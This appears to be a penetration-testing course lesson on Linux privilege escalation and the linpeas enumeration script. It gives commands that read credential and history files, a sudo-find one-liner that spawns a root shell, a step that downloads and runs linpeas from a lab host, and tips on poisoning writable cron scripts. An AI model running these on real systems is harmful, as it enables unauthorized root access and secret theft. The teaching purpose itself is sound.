---
title: Linux PrivEsc Methodology and linpeas
status: draft
level: intermediate
time: 75 min
created: 2026-12-20
prerequisites: [03-exploitation/04-shell-stabilization-and-transfer]
tools: [linpeas, pspy, sudo, find]
lab-safe: yes
---

# Lesson 05.01 — Linux PrivEsc Methodology and linpeas

> After this lesson you can run a complete manual enumeration sweep on a Linux host and interpret linpeas output to pick the most likely path to root.

## 1. Concept

Privilege escalation is enumeration again, aimed inward: *what can this user touch that leads to root?* You run a fixed checklist by hand, then confirm with an automated script (**linpeas**). The script finds candidates; *you* decide which to exploit.

Analogy: linpeas is a metal detector that beeps at everything shiny. Your job is to dig only where it's worth digging.

New terms (→ `GLOSSARY.md`): **privilege escalation**, **enumeration script**, **GTFOBins**, **writable PATH**.

## 2. Why it matters

- **Defender's view:** the same checks are a hardening audit — fix the SUID binary, the sudo rule, the writable cron script before an attacker finds them.
- **Attacker's view:** methodical enumeration roots most boxes; people fail not from lack of exploits but from skipping a check.

## 3. Essential commands (the manual sweep)

| Command | What it reveals |
|---------|--------------|
| `id; whoami; hostname; uname -a` | Who/where you are; kernel version |
| `sudo -l` | Commands you may run as root (huge) |
| `find / -perm -4000 -type f 2>/dev/null` | SUID binaries |
| `getcap -r / 2>/dev/null` | File capabilities |
| `cat /etc/crontab; ls -la /etc/cron.*` | Scheduled jobs |
| `find / -writable -type d 2>/dev/null` | Writable directories |
| `ps aux --forest` / `pspy` | Running processes / hidden cron |
| `cat /etc/passwd; ls -la /home/*` | Users, home dirs, keys |
| `netstat -tulpn` / `ss -tulpn` | Internal-only services |
| `env; cat ~/.bash_history` | Leaked secrets |

## 4. Demonstration

**Always start here:**

```bash
id
sudo -l
```

```text
uid=33(www-data) ...
Matching Defaults entries ...
User www-data may run the following commands:
    (root) NOPASSWD: /usr/bin/find
```

`sudo -l` showing `find` is an instant win (GTFOBins: `sudo find . -exec /bin/sh \;`). Always check it first.

**Then automate.** Transfer linpeas (Lesson 03.04) and run it:

```bash
wget http://192.168.56.1/linpeas.sh -O /tmp/lp.sh
chmod +x /tmp/lp.sh && /tmp/lp.sh | tee /tmp/lp.out
```

linpeas colour-codes findings: **red/yellow = highly likely privesc**. Read those sections first:

```text
[+] SUID - Check easy privesc ...
  /usr/bin/find  (Unknown SUID binary)        ← GTFOBins candidate
[+] Sudo version 1.8.21 ...
[+] Writable cron jobs ...
  /opt/backup.sh (writable by www-data)       ← poison this
```

What to notice: linpeas lists *candidates*; you confirm each against GTFOBins and the specific lessons that follow (SUID → 05.02, cron → 05.03, sudo/kernel → 05.04).

## 5. Hands-on practice

Target: *a lab box where you have a low-priv shell.*

1. Run the manual sweep top to bottom; record every notable line in `notes.md`.
2. Transfer and run linpeas; save output with `tee`.
3. List the three most promising findings (red/yellow).
4. For each, look it up on GTFOBins / in the next lessons.
5. Pick one, exploit it, and reach root.

## 6. Verification

- [ ] I ran `sudo -l` and read it first.
- [ ] I completed the full manual checklist.
- [ ] I ran linpeas and saved its output.
- [ ] I shortlisted candidates and escalated via one.

## 7. Check yourself

1. Why run `sudo -l` before anything else?
2. What is GTFOBins and how do you use it?
3. Why run the manual checks if linpeas exists?
4. What do linpeas's red/yellow highlights mean?

(Answers at the bottom.)

## 8. Ethics and safety note

Privesc enumeration is read-heavy and safe, but the exploits that follow change the system. Only on lab/authorized hosts. Don't leave linpeas or world-readable loot behind if cleanup is required. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save the manual sweep output, linpeas output, and your chosen path to `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add linux-privesc 05.01 (methodology and linpeas)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| `sudo -l` asks for password | No NOPASSWD / unknown pw | Skip; pursue SUID/cron/kernel instead |
| linpeas won't transfer | No wget/curl | Use `/dev/tcp`, nc, or base64 paste small chunks |
| linpeas output overwhelming | Default verbosity | Focus red/yellow; `-o` to limit sections |
| No obvious path | Missed a check | Re-run `pspy` for hidden cron; re-read writable files |

## Further reading

- GTFOBins (gtfobins.github.io); linpeas README; HackTricks "Linux Privilege Escalation".

## Answers

1. A sudo rule (especially NOPASSWD) is often a direct, reliable path to root and takes one second to check.
2. A catalogue of how common binaries can break out to a shell / read/write files when SUID or sudo-allowed; look up the binary name.
3. linpeas can miss context or time out; manual checks confirm findings and catch things you'd otherwise overlook.
4. They're the highest-confidence privilege-escalation candidates — investigate them first.
